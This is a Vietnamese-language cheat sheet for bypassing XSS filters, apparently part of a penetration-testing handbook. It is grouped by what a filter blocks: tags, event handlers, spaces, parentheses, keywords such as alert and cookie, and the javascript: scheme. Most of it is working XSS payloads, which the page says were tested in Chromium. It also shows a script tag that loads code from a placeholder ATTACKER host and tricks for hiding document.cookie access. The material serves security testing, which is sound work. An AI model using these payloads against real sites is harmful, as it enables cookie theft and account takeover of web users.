# Vượt bộ lọc XSS

Bộ lọc XSS tự viết thường dựa trên danh sách đen: chặn `<script>`, chặn `onerror`, chặn chữ `alert`... Danh sách đen luôn có kẽ hở vì HTML và JavaScript có quá nhiều cách viết cho cùng một việc. Trang này gom các kẽ hở đó theo **thứ bị chặn**.

> **Đã chạy thử** mọi payload trong trang trên Chromium 156, kèm bộ lọc giả lập cho từng mục (xoá `<script>` một lần, chặn tiền tố `javascript:`, chặn danh sách sự kiện...). Những dòng ghi "chưa thử" là ngoại lệ.

## Mục lục

- [Dò xem bộ lọc chặn gì](#dò-xem-bộ-lọc-chặn-gì)
- [Bị chặn thẻ](#bị-chặn-thẻ)
- [Bị chặn sự kiện](#bị-chặn-sự-kiện)
- [Bị chặn dấu cách hoặc dấu >](#bị-chặn-dấu-cách-hoặc-dấu-)
- [Bị chặn dấu ngoặc tròn](#bị-chặn-dấu-ngoặc-tròn)
- [Bị chặn từ khoá alert, eval, cookie](#bị-chặn-từ-khoá-alert-eval-cookie)
- [Bị chặn javascript:](#bị-chặn-javascript)
- [Chỗ nào được giải mã?](#chỗ-nào-được-giải-mã)
- [Giới hạn độ dài](#giới-hạn-độ-dài)
- [Bộ lọc xoá chuỗi một lần](#bộ-lọc-xoá-chuỗi-một-lần)
- [Khi trang dùng thư viện làm sạch HTML](#khi-trang-dùng-thư-viện-làm-sạch-html)

## Dò xem bộ lọc chặn gì

Đừng gửi cả payload rồi đoán. Hãy tách payload ra từng phần và gửi lần lượt, mỗi lần thêm một chút:

```text
<b>p2h</b>
<img>
<img src=x>
<img src=x onerror>
<img src=x onerror=p2h>
<img src=x onerror=alert>
<img src=x onerror=alert(1)>
```

Lần đầu tiên bị chặn cho biết chính xác thứ bộ lọc không thích. Khi biết thẻ hoặc sự kiện bị chặn, có thể dùng Burp Intruder với danh sách thẻ và sự kiện chép từ [XSS cheat sheet của PortSwigger](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) để tìm cái còn lọt. Danh sách chỉ vài trăm dòng, nhớ đặt giới hạn tốc độ. Cách dò bộ lọc nói chung có trong [Đọc bộ lọc](../00-Phuong-Phap/03-Vuot-Bo-Loc.md).

## Bị chặn thẻ

| Bộ lọc chặn | Payload | Vì sao lọt |
|---|---|---|
| `<script` (phân biệt hoa thường) | `<ScRiPt>alert(1)</ScRiPt>` | Tên thẻ HTML không phân biệt hoa thường |
| `<img` | `<image src=x onerror=alert(1)>` | Trình duyệt tự đổi `<image>` thành `<img>` |
| Mọi thẻ quen thuộc | `<xss oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto>` | Thẻ tự đặt tên vẫn nhận thuộc tính sự kiện. Sự kiện này tự chạy, không cần focus |
| Mọi thẻ quen thuộc | `<xss id=x tabindex=1 onfocus=alert(1)>` kèm `#x` ở cuối URL | `tabindex` giúp thẻ lạ nhận được focus, fragment `#x` đưa focus tới nó |
| Mọi thẻ quen thuộc | `<xss autofocus tabindex=1 onfocus=alert(1)></xss>` | Như trên, dùng `autofocus` thay cho fragment |
| Chỉ cho phép thẻ SVG | `<svg><animate onbegin=alert(1) attributeName=x dur=1s>` | Hoạt ảnh SVG có sự kiện riêng. `<set>` và `<animatetransform>` cũng được |
| `<script>` có mã bên trong | `<script src=data:,alert(1)></script>` | Thẻ script rỗng, mã nằm trong URL `data:` |
| Thêm cả thuộc tính `src` | `<svg><script href=data:,alert(1) />` | Thẻ script của SVG dùng `href` thay cho `src` |

Hai payload dùng `onfocus` cần cửa sổ trình duyệt đang được focus, xem lưu ý ở [README](README.md#payload-tự-chạy-không-cần-ai-bấm).

## Bị chặn sự kiện

Bộ lọc hay chặn `onerror`, `onload`, `onclick`, `onmouseover`, `onfocus`. Những sự kiện tự chạy khác (đã thử với bộ lọc chặn đúng năm sự kiện trên):

```text
<details open ontoggle=alert(1)>
<style>@keyframes x{}</style><b style="animation-name:x" onanimationstart=alert(1)>a</b>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<body onpageshow=alert(1)>
<xss oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto>
```

**Khi mọi thuộc tính `on...` và `href` đều bị chặn**, SVG còn một mẹo: dùng hoạt ảnh để **gán** thuộc tính `href` cho liên kết, thay vì viết thẳng nó ra.

```text
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Bấm vào đây</text></a></svg>
```

Bộ lọc không thấy chữ `href=` nào. Khi trang tải, `<animate>` đặt `href` của thẻ `<a>` thành `javascript:alert(1)`. Cách này cần nạn nhân bấm vào chữ.

## Bị chặn dấu cách hoặc dấu >

| Tình huống | Payload | Ghi chú |
|---|---|---|
| Không có dấu cách | `<svg/onload=alert(1)>` | Dấu `/` ngăn cách tên thẻ và thuộc tính |
| Không có dấu cách | `<img/src/onerror=alert(1)>` | `src` rỗng cũng làm ảnh lỗi |
| Không có dấu `>` | `<svg/onload=alert(1)//` | Thẻ kết thúc ở dấu `>` đầu tiên phía sau trong trang. `//` biến phần thừa thành chú thích JavaScript |
| Không có dấu `>` | `<img src=x onerror=alert(1) ` (có dấu cách cuối) | Tương tự, phần thừa của trang thành các thuộc tính vô hại |

Cẩn thận với `<img/src=x/onerror=alert(1)>`: **không chạy**, vì giá trị không có dấu nháy kéo dài tới tận dấu cách hoặc `>`, nên `src` mang nguyên giá trị `x/onerror=alert(1)`. Muốn dùng `/` sau một giá trị thì giá trị đó phải có dấu nháy: `<img/src="x"/onerror=alert(1)>`.

Tab, xuống dòng, form feed (`%09`, `%0a`, `%0c` trong URL) cũng là khoảng trắng hợp lệ giữa các thuộc tính (theo đặc tả HTML, chưa thử riêng).

## Bị chặn dấu ngoặc tròn

| Payload | Vì sao chạy |
|---|---|
| `` <img src=x onerror=alert`1`> `` | Gọi hàm bằng template literal có gắn thẻ (tagged template) |
| `<img src=x onerror="window.onerror=alert;throw 1">` | Gán `alert` làm trình xử lý lỗi toàn cục, rồi ném lỗi để nó được gọi |
| `<script>onerror=alert;throw 1</script>` | Như trên, trong thẻ script không cần `window.` |
| `<script>{onerror=alert}throw 1</script>` | Biến thể không cần dấu chấm phẩy |
| `<script>throw onerror=alert,1</script>` | Gán và ném trong cùng một biểu thức |
| `<svg onload=alert&#40;1&#41;>` | Thuộc tính được giải mã thực thể trước khi chạy |
| `<svg><script>alert&#40;1&#41;</script></svg>` | Script của SVG được giải mã thực thể (script của HTML thì không) |
| `<img src=x onerror="location='javascript:alert%281%29'">` | URL `javascript:` được giải mã `%28`, `%29` trước khi chạy |

Một bẫy đã kiểm thử: `<img src=x onerror="{onerror=alert}throw 1">` **không chạy**. Bên trong thuộc tính sự kiện của một thẻ, tên `onerror` trỏ tới thuộc tính `onerror` **của chính thẻ đó** chứ không phải của `window`. Vì vậy trong thuộc tính sự kiện phải viết rõ `window.onerror=alert`.

Còn `<script>alert&#40;1&#41;</script>` (script của HTML) thì không chạy: thực thể không được giải mã trong thẻ script, JavaScript nhìn thấy nguyên văn `&#40;` và báo lỗi cú pháp.

## Bị chặn từ khoá alert, eval, cookie

| Payload | Ý tưởng |
|---|---|
| `<img src=x onerror=top['al'+'ert'](1)>` | Truy cập thuộc tính bằng chuỗi ghép. Thay `top` bằng `self`, `window`, `parent` |
| `` <img src=x onerror=self[`al`+`ert`]`1`> `` | Như trên, không cần dấu nháy và ngoặc tròn |
| `<img src=x onerror=window[atob('YWxlcnQ=')](1)>` | Tên hàm viết bằng base64 |
| `<img src=x onerror=eval(atob('YWxlcnQoMSk='))>` | Toàn bộ mã viết bằng base64 |
| `<img src=x onerror=Function('ale'+'rt(1)')()>` | Tạo hàm từ chuỗi, khi `eval` bị chặn |
| `<img src=x onerror=[].constructor.constructor('ale'+'rt(1)')()>` | Lấy `Function` qua mảng rỗng, khi chữ `Function` cũng bị chặn |
| `<img src=x onerror=setTimeout('ale'+'rt(1)')>` | `setTimeout` nhận chuỗi mã |
| `<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>` | Mã viết bằng số thứ tự ký tự |
| `<img src=x onerror=alert(1)>` | Escape Unicode được phép trong tên biến của JavaScript |
| `<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>` | Thực thể HTML trong thuộc tính, được giải mã trước khi chạy |
| `<img src=x onerror=import('data:text/javascript,alert(1)')>` | Nạp mã từ URL `data:` dưới dạng module |

Cùng ý tưởng với các từ khoá khác: `document['coo'+'kie']` thay cho `document.cookie`, `window['fe'+'tch']` thay cho `fetch`. Còn nếu chỉ chữ `alert` bị chặn, đơn giản nhất là dùng `print()`, `confirm(1)` hoặc `prompt(1)` để chứng minh, vì payload thật của bạn đằng nào cũng là đoạn gửi dữ liệu ra ngoài.

Escape `a` chỉ dùng được trong tên biến và trong chuỗi. Không thể dùng nó để viết dấu ngoặc hay dấu chấm.

## Bị chặn javascript:

Hai kiểu bộ lọc hay gặp: kiểm tra giá trị **bắt đầu bằng** `javascript:` (phân biệt hoa thường), hoặc kiểm tra giá trị **có chứa** `javascript:` (không phân biệt hoa thường). Kết quả kiểm thử với thẻ `<a href="...">`:

| Gửi (dạng trong URL) | Lọt kiểu "bắt đầu bằng" | Lọt kiểu "có chứa" |
|---|---|---|
| `JAVASCRIPT:alert(1)` | Có | Không |
| `%20javascript:alert(1)` (dấu cách ở đầu) | Có | Không |
| `%01javascript:alert(1)` (ký tự điều khiển ở đầu) | Có | Không |
| `java%09script:alert(1)` (tab ở giữa) | Có | Có |
| `java%26%23x09;script:alert(1)` (`&#x09;`) | Có | Có |
| `jav%26NewLine;ascript:alert(1)` (`&NewLine;`) | Có | Có |
| `%26%23106;avascript:alert(1)` (`&#106;`) | Có | Có |
| `%26%23x6A;avascript:alert(1)` (`&#x6A;`) | Có | Có |
| `%26%230000106avascript:alert(1)` (`&#0000106`, không có `;`) | Có | Có |
| `javascript%26colon;alert(1)` (`&colon;`) | Có | Có |
| `javascript%26%2358;alert(1)` (`&#58;`) | Có | Có |

Vì sao chạy được:

1. Trình duyệt **giải mã thực thể HTML** trong giá trị thuộc tính trước tiên. `&#106;` thành `j`, `&colon;` thành `:`, `&#x09;` thành tab. Số có thêm chữ số `0` ở đầu, hay thiếu dấu `;`, vẫn được giải mã.
2. Sau đó trình phân tích URL **bỏ ký tự điều khiển và dấu cách ở đầu, xoá mọi tab và xuống dòng** ở bất kỳ đâu.
3. Tên giao thức không phân biệt hoa thường.

Cột đầu tiên là dạng bạn gửi trong URL: dấu `&` phải viết thành `%26` và `#` thành `%23`. Nếu không, `&` sẽ cắt tham số và `#` sẽ biến phần sau thành fragment, không bao giờ tới được server. Đây là lỗi rất hay gặp khi thử payload chứa thực thể HTML.

## Chỗ nào được giải mã?

Biết được dữ liệu đi qua lớp giải mã nào giúp bạn chọn đúng kiểu mã hoá:

| Vị trí | Thực thể HTML (`&#40;`) | Mã hoá URL (`%28`) | Escape JavaScript (`a`) |
|---|---|---|---|
| Giữa các thẻ HTML | Được giải mã, nhưng chỉ thành chữ, không tạo được thẻ mới | Không | Không |
| Thuộc tính thường, thuộc tính sự kiện | Được giải mã trước khi dùng | Không | Có, trong tên biến và chuỗi |
| Thuộc tính `srcdoc` | Được giải mã, rồi dùng làm HTML | Không | Không |
| Thẻ `<script>` của HTML | **Không** | Không | Có, trong tên biến và chuỗi |
| Thẻ `<script>` bên trong `<svg>` | Được giải mã | Không | Có |
| URL `javascript:` | Có, nếu URL nằm trong thuộc tính | Được giải mã | Có |

Các ô quan trọng (thuộc tính sự kiện, `srcdoc`, script của HTML và của SVG, URL `javascript:`) đều có payload đã chạy thử ở các mục trên. Ngoài ra, nếu server tự giải mã URL hai lần, hãy thử mã hoá hai lần (`%253C` cho `<`), xem [Mã hoá và giải mã](../00-Phuong-Phap/04-Ma-Hoa-Va-Giai-Ma.md).

## Giới hạn độ dài

Một payload tự chạy rất ngắn là `<svg/onload=alert(1)>` (21 ký tự). Khi mã thật dài hơn nhiều so với chỗ được phép, hãy để payload chỉ làm một việc: **nạp phần mã còn lại từ chỗ khác**.

**Đưa mã vào fragment của URL** (phần sau `#` không gửi lên server, không bị lọc, không tính vào giới hạn):

```text
<svg/onload=eval(decodeURIComponent(location.hash.slice(1)))>
```

Gửi link dạng `https://target/?q=PAYLOAD#alert(1)`, phần `alert(1)` sẽ được chạy. Nên giữ `decodeURIComponent`, vì trình duyệt tự mã hoá một số ký tự trong fragment (dấu cách, dấu nháy kép). Bản không có `decodeURIComponent` cũng chạy được với mã đơn giản.

**Nạp script từ máy bạn:**

```text
<script src=//ATTACKER/x.js></script>
```

`//ATTACKER` dùng cùng giao thức với trang hiện tại, nên máy của bạn phải phục vụ được HTTPS nếu trang mục tiêu là HTTPS.

**Chia payload qua nhiều ô nhập** (khi nhiều trường cùng được in ra gần nhau): mở chú thích JavaScript `/*` ở cuối trường đầu, đóng `*/` ở đầu trường sau, để phần HTML ở giữa trở thành chú thích. Cách này phụ thuộc hoàn toàn vào bố cục trang, không có payload chung.

## Bộ lọc xoá chuỗi một lần

Bộ lọc xoá `<script>` khỏi dữ liệu nhưng **chỉ chạy một lượt**:

```text
<scr<script>ipt>alert(1)</script>
```

Xoá `<script>` ở giữa, hai nửa còn lại ghép thành `<script>` mới. Cách này áp dụng cho mọi từ bị xoá (không phải bị chặn): `onerror`, `javascript`, `alert`... Nếu bộ lọc phân biệt hoa thường, `<ScRiPt>` cũng lọt luôn (đã thử cả hai).

## Khi trang dùng thư viện làm sạch HTML

Nếu trang làm sạch HTML bằng DOMPurify hay thư viện tương tự ở bản mới nhất, đừng cố đấu trực tiếp với nó. Hãy tìm những chỗ khác:

- **Phiên bản cũ:** gõ `DOMPurify.version` trong Console, rồi tra các lỗi đã công bố cho phiên bản đó (nhiều bản cũ có lỗi mutation XSS).
- **Cấu hình nới lỏng:** tìm `ADD_TAGS`, `ADD_ATTR`, `ALLOWED_URI_REGEXP`, `SAFE_FOR_TEMPLATES` trong mã nguồn.
- **Xử lý sau khi làm sạch:** trang làm sạch xong lại thay chuỗi, cắt chuỗi, hoặc đưa kết quả vào một template phía trình duyệt. Mỗi bước sau đó có thể tạo lại thẻ nguy hiểm, hoặc `{{ }}` vẫn còn nguyên để AngularJS hay Vue tính toán.
- **DOM clobbering:** thẻ có `id` hoặc `name` được làm sạch cho qua, nhưng chúng ghi đè biến toàn cục mà JavaScript của trang tin dùng.
